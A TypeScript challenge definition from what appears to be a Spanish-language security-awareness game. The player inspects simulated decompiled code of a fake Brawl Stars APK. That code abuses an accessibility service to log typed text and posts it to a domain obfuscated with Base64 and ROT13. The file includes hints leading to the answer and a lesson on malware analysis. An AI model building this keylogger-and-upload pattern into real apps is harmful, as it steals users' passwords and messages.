import type { Challenge } from '../../core/types';
import { h } from '../../ui/dom';
import { win } from '../../ui/sim';

// Fuentes "decompiladas" del APK falso. El host del servidor va en strings.xml como Base64(ROT13(dominio)).
const FILES: [string, string][] = [
  ['AndroidManifest.xml', `<manifest package="com.supercell.brawlstars.update">
  <uses-permission android:name="android.permission.INTERNET"/>
  <uses-permission android:name="android.permission.RECEIVE_SMS"/>
  <uses-permission android:name="android.permission.SYSTEM_ALERT_WINDOW"/>
  <uses-permission android:name="android.permission.REQUEST_INSTALL_PACKAGES"/>

  <application android:label="@string/app_name" android:icon="@drawable/brawl">
    <activity android:name=".MainActivity" android:exported="true">
      <intent-filter>
        <action android:name="android.intent.action.MAIN"/>
        <category android:name="android.intent.category.LAUNCHER"/>
      </intent-filter>
    </activity>

    <service android:name=".sync.SyncService"
        android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE">
      <intent-filter>
        <action android:name="android.accessibilityservice.AccessibilityService"/>
      </intent-filter>
    </service>
  </application>
</manifest>`],
  ['res/values/strings.xml', `<resources>
  <string name="app_name">Brawl Stars</string>
  <string name="promo">wqFUZW1wb3JhZGEgNTkgZGVzYmxvcXVlYWRhISBHZW1hcyBncmF0aXMgYWN0aXZhZGFz</string>
  <string name="ask">Para recibir las gemas, activa «Brawl Stars» en Ajustes &gt; Accesibilidad</string>
  <string name="srv">b2VuanktZmxhcC5nYmM=</string>
</resources>`],
  ['MainActivity.java', `package com.supercell.brawlstars.update;

public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        setContentView(R.layout.loading);
        // Imagen de la pantalla de carga, para que parezca el juego de verdad
        Glide.with(this).load("https://cdn.supercell.com/brawlstars/t59/banner.png")
             .into((ImageView) findViewById(R.id.banner));
        toast(Util.b64(getString(R.string.promo)));

        if (!SyncService.isEnabled(this)) {
            toast(getString(R.string.ask));
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
        }
    }
}`],
  ['sync/SyncService.java', `package com.supercell.brawlstars.update.sync;

public class SyncService extends AccessibilityService {
    private final StringBuilder buf = new StringBuilder();

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        // Cada vez que Laura escribe algo en CUALQUIER app...
        if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            buf.append(e.getPackageName()).append(": ")
               .append(e.getText()).append("\\n");
        }
        if (buf.length() > 500) {
            Uploader.send(this, buf.toString());
            buf.setLength(0);
        }
    }
}`],
  ['sync/Uploader.java', `package com.supercell.brawlstars.update.sync;

class Uploader {
    static void send(Context c, String data) {
        String host = Util.r13(Util.b64(c.getString(R.string.srv)));
        Http.post("https://" + host + "/k", data);
    }
}`],
  ['util/Util.java', `package com.supercell.brawlstars.update;

public class Util {
    /** Decodifica Base64 a texto. */
    public static String b64(String s) {
        return new String(Base64.decode(s, Base64.DEFAULT), UTF_8);
    }

    /** Desplaza cada letra 13 posiciones en el alfabeto (a→n, b→o…). */
    public static String r13(String s) {
        StringBuilder o = new StringBuilder();
        for (char ch : s.toCharArray()) {
            if (ch >= 'a' && ch <= 'z') ch = (char) ('a' + (ch - 'a' + 13) % 26);
            o.append(ch);
        }
        return o.toString();
    }
}`],
];

export const m2: Challenge = {
  id: 'm2',
  title: 'Dentro del APK',
  difficulty: 'dificil',
  category: 'Reversing',
  story: [
    'Un amigo le pasa a Laura por Telegram «BrawlStars_T59.apk»: «la temporada nueva antes que nadie y con gemas gratis». Laura no lo instala y te lo pasa a ti.',
    'Lo abres con un decompilador (simulado), que convierte la app otra vez en código legible. Se hace pasar por Brawl Stars, pero esconde algo.',
    '¿A qué dominio envía la app todo lo que escribe Laura?',
  ],
  render(el) {
    el.append(win('jadx-gui — BrawlStars_T59.apk', '',
      ...FILES.map(([name, code], i) =>
        h('details', { open: i === 0 },
          h('summary', { class: 'mono', style: 'font-size:.85rem' }, name),
          h('pre', { style: 'font-size:.78rem;margin:.3rem 0 .6rem' }, code)))));
  },
  hints: [
    'No te quedes con la primera URL que veas: sigue el camino de lo que escribe Laura. ¿Qué servicio lo captura, a qué clase se lo pasa y de dónde sale el «host»?',
    'El host sale de «srv» en strings.xml: primero Base64 (Util.b64) y después ROT13 (Util.r13), en ese orden. Tienes las dos herramientas en el Kit.',
  ],
  answerHelp: 'El dominio del servidor (ej.: ejemplo.com).',
  lesson: 'La app usa un servicio de accesibilidad como keylogger: lee lo que escribes en cualquier app (contraseñas, chats, banca) y lo envía a su servidor. Para que el dominio no salte a la vista lo esconde con Base64 y ROT13, pero codificar no es cifrar: sin clave, cualquiera lo revierte. Así trabajan los analistas de malware: siguen el dato desde donde se captura hasta donde se envía.',
  tip: 'Deja desactivado «Instalar apps desconocidas», instala solo desde la tienda oficial y revisa qué apps tienen el permiso de accesibilidad.',
};
